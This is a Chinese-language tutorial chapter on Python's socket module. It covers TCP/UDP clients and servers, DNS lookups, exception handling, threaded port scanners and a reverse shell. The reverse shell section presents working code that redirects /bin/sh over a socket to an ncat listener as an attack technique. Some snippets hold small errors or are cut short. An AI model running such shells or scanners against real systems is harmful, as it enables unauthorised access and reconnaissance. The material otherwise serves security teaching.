当两个应用程序或进程交互时，它们使用特定的通信通道。套接字是这些通信通道的端点或入口点。我们可以使用套接字在两个进程之间、一个进程内部或不同机器上的进程之间建立通信通道。套接字有不同的类型，如 TCP 套接字、UDP 套接字和 UNIX 域套接字。

套接字是计算机节点内用于发送或接收数据的内部端点。套接字由本地和远程 IP 地址及端口以及传输协议定义。在 Python 中创建套接字是通过 `socket.socket()` 方法完成的。socket 方法的一般语法如下：

```
s = socket.socket(socket_family, socket_type, protocol=0)
```

上述语法表示地址族和传输层协议。

根据通信类型，套接字分类如下：

- TCP 套接字 (socket.SOCK_STREAM)
- UDP 套接字 (socket.SOCK_DGRAM)

TCP 和 UDP 之间的主要区别在于 TCP 是面向连接的，而 UDP 是非面向连接的。TCP 和 UDP 之间的另一个重要区别是 TCP 比 UDP 更可靠，因为它会检查错误并确保数据包按正确顺序传递给通信应用程序。而 UDP 比 TCP 更快，因为它不对数据包进行排序和错误检查。套接字也可以按族分类。可用的选项如下：

- UNIX 套接字 (socket.AF_UNIX)，它们在网络定义之前创建，基于数据
- 用于处理 IPv4 协议的 socket.AF_INET 套接字
- 用于处理 IPv6 协议的 socket.AF_INET6 套接字

还有另一种套接字类型称为**原始套接字**。这些套接字允许我们访问通信协议，有可能使用第 3 层（网络层）和第 4 层（传输层）协议，因此使我们能够直接访问协议以及其中接收到的信息。使用这种类型的套接字允许我们实现新协议并修改现有协议，绕过正常的 TCP/IP 协议。

关于网络数据包的处理，我们有特定的工具可用，例如 **Scapy** (https://scapy.net)，这是一个用 Python 编写的模块，用于处理数据包并支持多种网络协议。该工具允许创建和修改各种类型的网络数据包，实现捕获和嗅探数据包的功能。

既然我们已经分析了什么是套接字及其类型，现在我们将继续介绍 socket 模块及其提供的功能。

## socket 模块

处理套接字所需的类型和函数可以在 Python 的 socket 模块中找到。**socket 模块**提供了快速编写 TCP 和 UDP 客户端和服务器所需的所有功能。此外，它还提供了创建套接字服务器或客户端所需的每个函数。

当我们处理套接字时，大多数应用程序使用客户端/服务器的概念，其中有两个应用程序，一个充当服务器，另一个充当客户端，两者通过使用 TCP 或 UDP 等协议的消息传递进行通信：

- **服务器**：这代表一个等待客户端连接的应用程序。
- **客户端**：这代表一个连接到服务器的应用程序。

在 Python 的情况下，socket 构造函数返回一个用于处理 socket 方法的对象。当你安装 Python 发行版时，此模块默认安装。要检查它，我们可以从 Python 解释器中进行：

```
>>> import socket
>>> dir(socket)
['__builtins__', '__cached__', '__doc__', '__file__', '__loader__',
'__name__', '__package__', '__spec__', '_blocking_errnos', '_intenum_
converter', '_realsocket', '_socket', 'close', 'create_connection',
'create_server', 'dup', 'errno', 'error', 'fromfd', 'gaierror',
'getaddrinfo', 'getdefaulttimeout', 'getfqdn', 'gethostbyaddr',
'gethostbyname', 'gethostbyname_ex', 'gethostname', 'getnameinfo',
'getprotobyname', 'getservbyname', 'getservbyport', 'has_dualstack_ipv6',
'has_ipv6', 'herror', 'htonl', 'htons', 'if_indextoname', 'if_nameindex',
'if_nametoindex', 'inet_aton', 'inet_ntoa', 'inet_ntop', 'inet_pton',
'io', 'ntohl', 'ntohs', 'os', 'selectors', 'setdefaulttimeout',
'sethostname', 'socket', 'socketpair', 'sys', 'timeout']
```

在前面的输出中，我们可以看到此模块中所有可用的方法。在最常用的常量中，我们可以重点介绍以下内容：

- socket.AF_INET
- socket.SOCK_STREAM

要在特定机器上打开一个套接字，我们使用 socket 类构造函数，它接受族、套接字类型和协议作为参数。创建在 TCP 级别工作的套接字的典型调用是传递套接字族和类型作为参数：

```
>>> socket.socket(socket.AF_INET, socket.SOCK_STREAM)
```

在主要的 socket 方法中，我们可以重点介绍以下用于实现客户端和服务器的方法：

- **socket.accept()** 用于接受连接，并返回一个值对，如 (conn, address)。
- **socket.bind()** 用于绑定作为参数指定的地址。
- **socket.connect()** 用于连接到作为参数指定的地址。
- **socket.listen()** 用于在服务器或客户端上监听命令。
- **socket.recv(buflen)** 用于从套接字接收数据。方法参数指示它可以接收的最大数据量。
- **socket.recvfrom(buflen)** 用于接收数据和发送者的地址。
- **socket.recv_into(buffer)** 用于将数据接收到缓冲区中。
- **socket.send(bytes)** 用于向指定目标发送字节数据。
- **socket.sendto(data, address)** 用于向给定地址发送数据。
- **socket.sendall(data)** 用于将缓冲区中的所有数据发送到套接字。
- **socket.close()** 用于释放内存并结束连接。

在本节中，我们分析了 socket 模块中可用的内置方法，现在我们将继续学习可用于服务器和客户端方面的特定方法。

## 服务器和客户端套接字方法

在客户端-服务器架构中，有一个中央服务器为一组连接到它的机器提供服务。从服务器的角度来看，这些是我们可以使用的主要方法：

- **socket.bind(address)**：此方法允许我们将地址与套接字连接，要求套接字必须在建立与地址的连接之前打开。
- **socket.listen(count)**：此方法接受一个参数，即来自客户端的最大连接数，并开始 TCP 监听传入连接。
- **socket.accept()**：此方法使我们能够接受客户端连接，并返回一个包含两个值的元组，分别代表 client_socket 和 client_address。在使用此方法之前，你需要调用 `socket.bind()` 和 `socket.listen()` 方法。

从客户端的角度来看，这些是我们可以在套接字客户端中用于连接服务器的套接字方法：

- **socket.connect(ip_address)**：此方法将客户端连接到服务器的 IP 地址。
- **socket.connect_ext(ip_address)**：此方法与前一个方法具有相同的功能，并提供了在无法连接到该地址时返回错误的可能性。

`socket.connect_ex(address)` 方法对于使用套接字实现端口扫描非常有用。以下脚本显示了在本地主机机器上使用环回 IP 地址接口 127.0.0.1 打开的端口。你可以在 socket_ports_open.py 文件中找到以下代码：

```
import socket
ip = '127.0.0.1'
portlist = [21,22,23,80]
```

for port in portlist:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    result = sock.connect_ex((ip, port))
    print(port, ":", result)
    sock.close()

前面的代码正在检查本地主机接口上的ftp、ssh、telnet和http服务端口。以下可能是上述脚本的输出，其中每个端口的结果是一个数字，表示该端口是开放还是关闭。在此执行中，端口80返回值0，表示该端口是开放的。所有其他端口返回非零值，表示这些端口是关闭的：

```
$ python socket_ports_open.py
21 : 111
22 : 111
23 : 111
80 : 0
```

套接字也可用于与Web服务器、邮件服务器或许多其他类型的服务器进行通信。所需的一切就是找到描述相应协议的文档，并根据该协议编写发送和接收数据的代码。以下示例展示了如何使用套接字进行底层网络连接。

在下面的脚本中，我们正在连接到一个监听端口80的Web服务器，并访问该服务器内的特定路由以请求一个文本文档。你可以在`socket_web_server.py`文件中找到以下代码：

```
import socket
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect(('ftp.debian.org', 80))
cmd = 'GET http://ftp.debian.org/debian/README.mirrors.txt HTTP/1.0\r\n\r\n'.encode()
sock.send(cmd)
while True:
    data = sock.recv(512)
    if len(data) < 1:
        break
    print(data.decode(), end='')
sock.close()
```

执行上述脚本时，首先会看到服务器发送的用于描述文档的头部信息。例如，Content-Type头部表明该文档是一个纯文本文档。一旦服务器发送完头部信息，它会添加一个空行来表示头部结束，然后使用GET请求发送文件数据：

```
$ python socket_web_server.py
HTTP/1.1 200 OK
Connection: close
Content-Length: 86
Server: Apache
X-Content-Type-Options: nosniff
X-Frame-Options: sameorigin
Referrer-Policy: no-referrer
X-Xss-Protection: 1
Permissions-Policy: interest-cohort=()
Last-Modified: Sat, 04 Mar 2017 20:08:51 GMT
ETag: "56-549ed3b25abfb"
X-Clacks-Overhead: GNU Terry Pratchett
Content-Type: text/plain; charset=utf-8
Via: 1.1 varnish, 1.1 varnish
Accept-Ranges: bytes
Date: Sat, 05 Nov 2022 18:13:50 GMT
Age: 0
X-Served-By: cache-ams12774-AMS, cache-mad22040-MAD
X-Cache: MISS, MISS
X-Cache-Hits: 0, 0
X-Timer: S1667672030.956456,VS0,VE61
Vary: Accept-Encoding
The list of Debian mirror sites is available here: https://www.debian.org/mirror/list
```

## 使用套接字收集信息

套接字模块为我们提供了一系列方法，这些方法在需要将主机名转换为IP地址或反向转换时非常有用。用于收集有关IP地址或主机名更多信息的有用方法包括：

- **socket.gethostbyname(hostname)**：此方法返回一个字符串，将主机名转换为IPv4地址格式。此方法等同于我们可以在某些操作系统中找到的`nslookup`命令。
- **socket.gethostbyname_ex(name)**：此方法返回一个元组，其中包含特定域名的IP地址。如果我们看到多个IP地址，这意味着一个域名运行在多个IP地址上。
- **socket.getfqdn([domain])**：用于查找域名的完全限定名。
- **socket.gethostbyaddr(ip_address)**：此方法返回一个包含三个值的元组（主机名、名称、ip_address_list）。主机名代表与给定IP地址对应的主机，名称是与该IP地址关联的名称列表，ip_address_list是同一主机上可用的IP地址列表。
- **socket.getservbyname(servicename[, protocol_name])**：此方法允许你从端口号获取端口名称。
- **socket.getservbyport(port[, protocol_name])**：此方法执行与前一个方法相反的操作，允许你从端口号获取端口名称。

这些方法使用你的**互联网服务提供商（ISP）**提供的DNS服务器，为给定的地址和主机名实现DNS查找解析。以下脚本是一个示例，展示了我们如何使用这些方法从Python和Google DNS服务器获取信息。你可以在`socket_methods.py`文件中找到以下代码：

```
import socket
try:
    hostname = socket.gethostname()
    print("gethostname:", hostname)
    ip_address = socket.gethostbyname(hostname)
    print("Local IP address: %s" % ip_address)
    print("gethostbyname:", socket.gethostbyname('www.python.org'))
    print("gethostbyname_ex:", socket.gethostbyname_ex('www.python.org'))
    print("gethostbyaddr:", socket.gethostbyaddr('8.8.8.8'))
    print("getfqdn:", socket.getfqdn('www.google.com'))
    print("getaddrinfo:", socket.getaddrinfo("www.google.com", None, 0, socket.SOCK_STREAM))
except socket.error as error:
    print(str(error))
    print("Connection error")
```

在前面的代码中，我们使用套接字模块从特定域名和IP地址获取有关DNS服务器的信息。在下面的输出中，我们可以看到执行上述脚本的结果：

```
$ python socket_methods.py
gethostname: linux-hpelitebook8470p
Local IP address: 127.0.1.1
gethostbyname: 151.101.132.223
gethostbyname_ex: ('dualstack.python.map.fastly.net', ['www.python.org'], ['151.101.132.223'])
gethostbyaddr: ('dns.google', [], ['8.8.8.8'])
getfqdn: mad41s08-in-f4.1e100.net
getaddrinfo: [(<AddressFamily.AF_INET: 2>, <SocketKind.SOCK_STREAM: 1>, 6, '', ('142.250.178.164', 0)), (<AddressFamily.AF_INET6: 10>, <SocketKind.SOCK_STREAM: 1>, 6, '', ('2a00:1450:4003:807::2004', 0, 0, 0))]
```

在输出中，我们可以看到如何获取特定域名的DNS服务器、完全限定名以及IPv4和IPv6地址。获取有关域名背后服务器的信息是一个直接的过程。

在下面的示例中，我们使用`getservbyport()`方法从端口号获取服务名称。你可以在`socket_service_names.py`文件中找到以下代码：

```
import socket
def find_services_name():
    for port in [21, 22, 23, 25, 80]:
        print("Port: %s => service name: %s" % (port, socket.getservbyport(port, 'tcp')))
        print("Port: %s => service name: %s" % (53, socket.getservbyport(53, 'udp')))
if __name__ == '__main__':
    find_services_name()
```

执行上述脚本时，在输出中我们可以看到服务名称和关联的端口：

```
$ python socket_service_names.py
Port: 21 => service name: ftp
Port: 22 => service name: ssh
Port: 23 => service name: telnet
Port: 25 => service name: smtp
Port: 80 => service name: http
Port: 53 => service name: domain
```

在执行上述脚本时，我们看到如何获取每个TCP和UDP端口的服务名称。

## 管理套接字异常

在使用套接字模块时，重要的是要记住，在尝试与远程主机建立连接时可能会发生错误，因为服务器可能不可用。Python的套接字库中定义了不同类型的异常来处理不同的错误。为了处理这些异常，我们可以使用`try`和`except`块：

- **exception socket.timeout**：此块捕获与等待时间超时相关的异常。
- **exception socket.gaierror**：此块捕获在搜索有关IP地址信息期间发生的错误。例如，当我们使用`getaddrinfo()`和`getnameinfo()`方法时。
- **exception socket.error**：此块捕获通用的输入输出错误和通信错误。这是一个通用块，你可以在此捕获任何类型的异常。

以下示例展示了如何处理异常。你可以在`manage_socket_errors.py`文件中找到以下代码：

```
import socket
host = "domain/ip_address"
port = 80
try:
    mysocket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    print(mysocket)
    mysocket.settimeout(5)
except socket.error as error:
    print("socket create error: %s" % error)
try:
    mysocket.connect((host, port))
    print(mysocket)
except socket.timeout as error:
```

## 使用 socket 模块的基础客户端

既然我们已经回顾了客户端和服务器方法，我们可以开始测试如何从服务器发送和接收数据。一旦连接建立，我们可以使用 `send()` 和 `recv()` 方法进行 TCP 通信来发送和接收数据。对于 UDP 通信，我们可以改用 `sendto()` 和 `recvfrom()` 方法。你可以在 `socket_client_data.py` 文件中找到以下代码：

```python
import socket
host = input("Enter host name: ")
port = int(input("Enter port number: "))
try:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as socket_tcp:
        socket_tcp.settimeout(10)
        if (socket_tcp.connect_ex((host,port)) == 0):
            print("Established connection to the server %s in the port %s"
% (host, port))
            request = "GET / HTTP/1.1\r\nHost:%s\r\n\r\n" % host
            socket_tcp.send(request.encode())
            data = socket_tcp.recv(4096)
            print("Data:",repr(data))
            print("Length data:",len(data))
except socket.timeout as error:
    print("Timeout %s" %error)
except socket.gaierror as error:
    print("connection error to the server:%s" %error)
except socket.error as error:
    print("Connection error: %s" %error)
```

在前面的脚本中，当与某个 IP 地址发生连接超时时，它会抛出一个与 socket 连接相关的异常。如果你尝试获取关于不存在的特定域名或 IP 地址的信息，它很可能会抛出一个 `socket.gaierror` 异常，显示消息 `[Errno -2] Name or service not known`。

> 如果与我们的目标无法建立连接，它将抛出一个 `socket.error` 异常，消息为 `Connection error: [Errno 10061] No connection`。此消息意味着目标机器主动拒绝了其连接，并且无法在指定端口建立通信，该端口已关闭，或者目标已断开连接。

在本节中，我们分析了使用 socket 时可能发生的主要异常，以及它们如何帮助我们判断与服务器在某个端口的连接是否因超时而不可用，或者是否无法解析某个域名或 IP 地址。

在上面的脚本中，我们使用了一个 `try:except` 块来捕获无法连接时的异常并显示消息。我们还在发出请求和从服务器接收数据之前检查端口是否开放。

在前面的代码中，我们创建了一个 TCP socket 对象，然后将客户端连接到远程主机并发送一些数据。最后一步是接收一些数据并打印出响应。为此，我们使用 socket 对象的 `recv()` 方法将服务器的响应接收到 `data` 变量中。

到目前为止，我们已经分析了 socket 模块中客户端和服务器端可用的方法，并实现了一个基础客户端。

既然你已经了解了处理 IP 地址和域名的方法，包括管理异常和构建基础客户端，让我们继续学习如何使用 socket 实现端口扫描。

## 使用 socket 进行端口扫描

我们有像 Nmap 这样的工具来检查机器开放的端口。我们可以使用 socket 模块实现类似的功能，来检测目标机器上存在漏洞的开放端口。

在本节中，我们将回顾如何使用 socket 实现端口扫描。我们将实现一个端口扫描器来检查用户输入的端口。

## 实现端口扫描器

Socket 是网络通信的基本构建块，通过调用 `connect_ex()` 方法，我们可以轻松测试特定端口是打开、关闭还是被过滤。

以下 Python 代码允许你在本地或远程主机上搜索开放端口。该脚本扫描给定用户输入的 IP 地址上的选定端口，并将开放端口反馈给用户。如果端口被锁定，它还会揭示原因。

你可以在 `port_scanning` 文件夹内的 `socket_port_scanner.py` 文件中找到以下代码：

```python
import socket
import sys
from datetime import datetime
import errno
remoteServer    = input("Enter a remote host to scan: ")
remoteServerIP  = socket.gethostbyname(remoteServer)
print("Please enter the range of ports you would like to scan on the machine")
startPort       = input("Enter start port: ")
endPort         = input("Enter end port: ")
print("Please wait, scanning remote host", remoteServerIP)
time_init = datetime.now()
try:
    for port in range(int(startPort),int(endPort)):
        print ("Checking port {} ...".format(port))
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(5)
        result = sock.connect_ex((remoteServerIP, port))
        if result == 0:
            print("Port {}:    Open".format(port))
        else:
            print("Port {}:    Closed".format(port))
            print("Reason:",errno.errorcode[result])
        sock.close()
except KeyboardInterrupt:
    print("You pressed Ctrl+C")
    sys.exit()
except socket.gaierror:
    print('Hostname could not be resolved. Exiting')
    sys.exit()
except socket.error:
    print("Couldn't connect to server")
    sys.exit()
time_finish = datetime.now()
total =  time_finish - time_init
print('Port Scanning Completed in: ', total)
```

在前面的代码中，我们可以看到脚本开始获取与目标机器的 IP 地址和端口相关的信息。我们继续使用一个从 `startPort` 到 `endPort` 的 `for` 循环遍历所有端口，以分析其中的每个端口。我们通过显示完成端口扫描的总时间来结束脚本。

前面的代码将对目标主机的每个指定端口执行扫描。为此，我们使用 `connect_ex()` 方法来确定它是打开还是关闭。如果该方法返回 0 作为响应，则该端口被分类为 Open。如果它返回其他响应值，则该端口被分类为 Closed，并显示返回的错误代码。

在执行前面的脚本时，我们可以看到开放的端口以及完成端口扫描的时间（以秒为单位）。例如，端口 80 是开放的，其余端口是关闭的：

```
$ python socket_port_scanner.py
Enter a remote host to scan: scanme.nmap.org
Please enter the range of ports you would like to scan on the machine
Enter start port: 80
Enter end port: 82
Please wait, scanning remote host 45.33.32.156
Checking port 80 ...
Port 80:     Open
Checking port 81 ...
Port 81:     Closed
Reason: ECONNREFUSED
Port Scanning Completed in:  0:00:00.307595
```

我们继续实现一个更高级的端口扫描器，用户可以输入端口和 IP 地址或域名。

## 高级端口扫描器

以下 Python 脚本将允许我们使用 `portScanning` 和 `socketScan` 函数扫描一个 IP 地址。该程序通过用户输入的参数解析出的 IP 地址，在特定域名中搜索选定的端口。

在下面的脚本中，用户必须强制输入主机和至少一个端口或一个端口列表，每个端口用逗号分隔：

```
$ python socket_advanced_port_scanner.py -h
Usage: socket_portScan -H <Host> -P <Port>
Options:
  -h, --help  show this help message and exit
  -H HOST     specify host
  -P PORT     specify port[s] separated by comma
```

你可以在 `port_scanning` 文件夹内的 `socket_advanced_port_scanner.py` 文件中找到以下代码：

```python
import optparse
from socket import *
from threading import *
def socketScan(host, port):
    try:
        socket_connect = socket(AF_INET, SOCK_STREAM)
        socket_connect.settimeout(5)
        result = socket_connect.connect((host, port))
        print('[+] %d/tcp open' % port)
    except Exception as exception:
        print('[-] %d/tcp closed' % port)
        print('[-] Reason:%s' % str(exception))
    finally:
        socket_connect.close()
def portScanning(host, ports):
    try:
        ip = gethostbyname(host)
    except:
        print("[-] Cannot resolve '%s': Unknown host" %host)
        return
    try:
        name = gethostbyaddr(ip)
        print('[+] Scan Results for: ' + ip + " " + name[0])
    except:
```

print('[+] 扫描结果：' + ip)
for port in ports:
    t = Thread(target=socketScan, args=(ip, int(port)))
    t.start()

在前面的脚本中，我们实现了两种方法，允许我们使用 `portScanning` 和 `socketScan` 方法扫描 IP 地址，其中我们可以重点使用线程来为每个要分析的端口发起不同的请求。接下来，我们实现 `main()` 方法：

```python
def main():
    parser = optparse.OptionParser('socket_portScan ' + '-H <Host> -P <Port>')
    parser.add_option('-H', dest='host', type='string', help='specify host')
    parser.add_option('-P', dest='port', type='string', help='specify port[s] separated by comma')
    (options, args) = parser.parse_args()
    host = options.host
    ports = str(options.port).split(',')
    if (host == None) | (ports[0] == None):
        print(parser.usage)
        exit(0)
    portScanning(host, ports)
if __name__ == '__main__':
    main()
```

在前面的代码中，我们可以看到主程序，其中我们正在配置执行脚本所需的强制参数。收集到这些参数后，我们调用 `portScanning` 方法，该方法解析 IP 地址和主机名。然后我们调用 `socketScan` 方法，该方法使用 socket 模块来评估端口状态。

要执行前面的脚本，我们需要传递 IP 地址或域名以及以逗号分隔的端口列表作为参数。在执行前面的脚本时，我们可以看到为 `scanme.nmap.org` 域名指定的所有端口的状态：

```
$ python socket_advanced_port_scanner.py -H scanme.nmap.org -P 22,23,80,81
[+] 扫描结果：45.33.32.156 scanme.nmap.org
[-] 23/tcp 关闭
[+] 80/tcp 开放
[-] 原因：[Errno 111] 连接被拒绝
[+] 22/tcp 开放
[-] 81/tcp 关闭
[-] 原因：[Errno 111] 连接被拒绝
```

实现端口扫描器的主要优势在于，我们可以向主机上的一系列服务器端口地址发送请求，以确定远程机器上可用的服务。

现在你知道如何使用套接字实现端口扫描了，让我们继续学习如何在 Python 中使用套接字构建反向 shell。

## 使用套接字实现反向 shell

Shell 是一个可以作为系统及其提供给我们服务的接口的程序。要执行成功的攻击，有两种连接方式：反向连接和直接连接：

- 目标机器上的直接 shell 是监听连接请求的那个，也就是说，它运行充当服务器的软件，监听特定端口，等待客户端建立连接，然后将 shell 交给你。这是一个绑定 shell，监听器在目标机器上配置和执行。
- 在反向 shell 攻击中，远程系统被迫向攻击者控制的系统发送连接请求，该系统正在监听请求。这创建了一个到目标受害者系统的远程 shell。在这种情况下，是目标机器连接到服务器，监听器在攻击机器上配置和执行。

在反向 shell 中，攻击者的机器必须有一个开放的端口，该端口将负责接收反向连接。我们可以使用 netcat (https://nmap.org/ncat/) 等工具在本地主机的特定端口上实现我们的监听器。

要在 Python 中实现 **反向 shell**，需要 socket 模块，该模块包含创建 TCP 客户端和服务器所需的所有功能。借助 Socket 类的 `connect()` 方法，可以建立到特定 IP/域名和端口的连接。

以下示例要求用户配置一个监听器，例如 netcat，我们将在分析代码后看到其执行。

下一步是最重要的，因为它允许我们复制对应于套接字输入、输出和错误流的文件描述符，然后将它们链接到一个新线程，该线程将生成 shell。

你可以在 `reverse_shell.py` 文件中找到以下代码：

```python
import socket
import subprocess
import os
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect(("127.0.0.1", 45678))
os.dup2(sock.fileno(), 0)
os.dup2(sock.fileno(), 1)
os.dup2(sock.fileno(), 2)
shell_remote = subprocess.call(["/bin/sh", "-i"])
proc = subprocess.call(["/bin/ls", "-i"])
```

一旦我们获得了 shell，我们就可以使用 `/bin/ls` 命令获取目录列表，但首先，我们需要通过命令输出建立与套接字的连接。我们通过 `os.dup2(sock.fileno())` 指令作为系统调用包装器来实现这一点，该指令允许复制文件描述符，以便 `/bin/bash` 程序的所有交互都通过套接字发送给攻击者。

为了成功执行前面的脚本并获得反向 shell，我们需要启动一个监听前面地址和端口的进程。例如，我们可以运行名为 **Netcat** (http://netcat.sourceforge.net) 的应用程序，该工具允许我们使用 TCP 和 UDP 协议在网络上读写数据。在主要选项中，我们可以重点介绍：

- -l：监听模式
- -v：详细模式，为我们提供更多细节
- -n：我们表示不想使用 DNS
- -p：必须在下面指定端口号
- -w：客户端连接超时
- -k：即使客户端断开连接，服务器也保持运行
- -u：通过 UDP 使用 netcat
- -e：运行

要在目标计算机上监听，我们可以使用以下命令：

```
$ ncat -lvnp <listen_port>
```

在以下输出中，我们可以看到在预先启动 ncat 命令后执行前面脚本的结果：

```
$ ncat -l -v -p 45678
Ncat: Version 7.92 ( https://nmap.org/ncat )
Ncat: Listening on :::45678
Ncat: Listening on 0.0.0.0:45678
Ncat: Connection from 127.0.0.1.
Ncat: Connection from 127.0.0.1:58844.
[*] 连接已建立
sh-5.1$ whoami
whoami
linux
sh-5.1$
```

现在你知道如何使用套接字实现反向 shell 了，让我们继续学习如何在 Python 中构建面向 TCP 协议连接的套接字，以在客户端和服务器之间传递消息。

## 实现简单的 TCP 客户端和 TCP 服务器

在本节中，我们将介绍使用 TCP 协议在客户端和服务器之间传递消息的应用程序的概念。开发此应用程序背后的概念是，套接字服务器负责接受来自特定 IP 地址和端口的客户端连接。

## 使用套接字实现服务器和客户端

在 Python 中，可以创建一个充当客户端或服务器的套接字。

开发此应用程序背后的想法是，客户端可以通过套接字连接到给定的主机、端口和协议。另一方面，套接字服务器负责在特定端口和协议内接收客户端连接：

1. 首先，为服务器创建一个套接字对象：

```python
server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
```

2. 创建套接字对象后，我们需要使用 `bind` 方法确定服务器将在哪个端口上监听。对于 TCP 套接字，`bind` 方法的参数是一个包含主机和端口的元组。

`bind(IP, PORT)` 方法允许你将主机和端口与特定套接字关联起来，考虑到 1-1024 范围内的端口保留给标准协议。通过以下指令，我们本地主机上的服务器正在监听 9999 端口：

```python
server.bind(("localhost", 9999))
```

3. 接下来，我们需要使用套接字的 `listen()` 方法来接受传入的客户端连接并开始监听。`listen` 方法需要一个参数，指示我们希望客户端接受的最大连接数：

```python
server.listen(10)
```

4. `accept()` 方法将用于接受来自客户端套接字的请求。此方法保持等待传入连接并阻塞执行，直到收到响应。这样，服务器套接字等待另一个主机客户端接收输入连接：

```python
socket_client, (host, port) = server.accept()
```

5. 一旦我们有了这个套接字对象，我们就可以通过它与客户端通信，使用 `recv()` 和 `send()` 方法进行 TCP 通信（或使用 `recvfrom()` 和 `sendfrom()` 进行 UDP 通信），这些方法分别允许我们接收和发送消息。

`recv()` 方法接受一个参数，即要接受的最大字节数，而 `send()` 方法接受用于发送数据接收确认的数据作为参数：

```python
received_data = socket_client.recv(1024)
print("Received data: ", received_data)
socket_client.send(received)
```

6. 要创建客户端，我们必须创建套接字对象，使用 `connect()` 方法连接到服务器，并使用 `send()` 方法向服务器发送消息。`connect()` 方法中的方法参数是一个包含主机和端口参数的元组，就像前面提到的 `bind()` 方法一样：

```python
socket_client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
socket_client.connect(("localhost", 9999))
socket_client.send("message")
```

让我们看一个完整的示例，其中客户端向服务器发送一条消息，服务器重复收到的消息。

## 实现 TCP 服务器

在下面的示例中，我们将实现一个多线程 TCP 服务器。服务器套接字在本地主机 9999 上打开一个 TCP 套接字，并在无限循环中监听请求。当服务器从客户端套接字收到请求时，它将返回一条消息，表明已从另一台机器建立连接。你可以在 `tcp_client_server` 文件夹内的 `tcp_server.py` 文件中找到以下代码：

```python
import socket
SERVER_IP    = "127.0.0.1"
SERVER_PORT  = 9999
server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.bind((SERVER_IP, SERVER_PORT))
server.listen(5)
print("[*] Server Listening on %s:%d" % (SERVER_IP, SERVER_PORT))
client, addr = server.accept()
client.send("I am the server accepting connections on port 999...".encode())
print("[*] Accepted connection from: %s:%d" % (addr[0], addr[1]))
while True:
    request = client.recv(1024).decode()
    print("[*] Received request :%s" % (request))
    if request!="quit":
        client.send(bytes("ACK","utf-8"))
    else:
        break
client.close()
server.close()
```

在前面的代码中，`while` 循环使服务器程序保持运行，不允许脚本结束。`server.listen(5)` 指令告诉服务器开始监听，最大连接积压数设置为五个客户端。

执行服务器脚本时，我们可以看到它正在监听的 IP 地址和端口，以及从客户端收到的消息：

```
$ python tcp_server.py
[*] Server Listening on 127.0.0.1:9999
[*] Accepted connection from: 127.0.0.1:49300
[*] Received request :hello world
[*] Received request :quit
```

服务器套接字在端口 9999 上打开一个 TCP 套接字，并在无限循环中监听请求。当服务器从客户端套接字收到请求时，它将返回一条消息，表明已从另一台机器建立连接。

## 实现 TCP 客户端

客户端套接字打开与服务器创建的相同类型的套接字，并向服务器发送消息。服务器响应并结束其执行，关闭客户端套接字。

在下面的示例中，我们通过标准端口 9998 在地址 127.0.0.1 上配置一个 HTTP 服务器。我们的客户端将连接到相同的 IP 地址和端口，以在响应中接收 1024 字节的数据，并将其存储在名为 `buffer` 的变量中，以便稍后向用户显示该变量。你可以在 `tcp_client_server` 文件夹内的 `tcp_client.py` 文件中找到以下代码：

```python
import socket
host="127.0.0.1"
port = 9999
try:
    mysocket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    mysocket.connect((host, port))
    print('Connected to host '+str(host)+' in port: '+str(port))
    message = mysocket.recv(1024)
    print("Message received from the server", message.decode())
    while True:
        message = input("Enter your message > ")
        mysocket.sendall(bytes(message.encode('utf-8')))
        if message== "quit":
            break
except socket.errno as error:
    print("Socket error ", error)
finally:
    mysocket.close()
```

在前面的代码中，`s.connect((host,port))` 指令将客户端连接到服务器，`s.recv(1024)` 方法接收服务器发送的消息。

执行客户端脚本时，我们可以看到它连接的 IP 地址和端口、从服务器收到的消息以及正在发送到服务器的消息：

```
$ python tcp_client.py
Connected to host 127.0.0.1 in port: 9999
Message received from the server I am the server accepting connections on port 999...
Enter your message > hello world
Enter your message > quit
```

现在你知道如何在 Python 中实现面向 TCP 协议的套接字，用于客户端和服务器之间的消息传递，让我们继续学习如何构建一个使用 UDP 协议在客户端和服务器之间传递消息的应用程序。

## 实现简单的 UDP 客户端和 UDP 服务器

在本节中，我们将回顾如何使用 Python 的 `socket` 模块设置你自己的 UDP 客户端-服务器应用程序。该应用程序将是一个服务器，它在特定端口上监听所有连接和消息，并将客户端和服务器之间交换的任何消息打印到控制台。

**UDP** 是一个与 TCP 处于同一层级的协议，即在 IP 层之上。它为使用它的应用程序提供无连接模式的服务。该协议适用于需要高效通信且不必担心数据包丢失的应用程序。UDP 的典型应用是互联网电话和视频流。

在 Python 中使用 TCP 和 UDP 的唯一区别在于，创建 UDP 套接字时，你需要使用 `SOCK_DGRAM` 而不是 `SOCK_STREAM`。TCP 和 UDP 的主要区别在于 UDP 不是面向连接的，这意味着无法保证我们的数据包能够到达目的地，并且如果传输失败也不会有错误通知。

现在我们将实现之前看到的用于在客户端和服务器之间传递消息的相同应用程序。唯一的区别是现在我们将使用 UDP 协议而不是 TCP。

我们将创建一个同步 UDP 服务器，这意味着每个请求必须等待前一个请求的处理过程结束。`bind()` 方法将用于将端口与 IP 地址关联。要接收消息，我们使用 `recvfrom()` 方法。要发送请求，我们使用 `sendto()` 方法。

## 实现 UDP 服务器

与 TCP 版本的主要区别在于，UDP 无法控制客户端和服务器之间发送的数据包中的错误。TCP 套接字和 UDP 套接字的另一个区别是，在创建套接字对象时，你需要指定 `SOCK_DGRAM` 而不是 `SOCK_STREAM`。你可以在 `udp_client_server` 文件夹内的 `udp_server.py` 文件中找到以下代码：

```python
import socket,sys
SERVER_IP = "127.0.0.1"
SERVER_PORT = 6789
socket_server=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
socket_server.bind((SERVER_IP,SERVER_PORT))
print("[*] Server UDP Listening on %s:%d" % (SERVER_IP,SERVER_PORT))
while True:
    data,address = socket_server.recvfrom(4096)
    socket_server.sendto("I am the server accepting connections...".encode(),address)
    data = data.strip()
    print("Message %s received from %s: " % (data.decode(), address))
    try:
        response = "Hi %s" % sys.platform
    except Exception as e:
        response = "%s" % sys.exc_info()[0]
    print("Response",response)
    socket_server.sendto(bytes(response,encoding='utf8'),address)
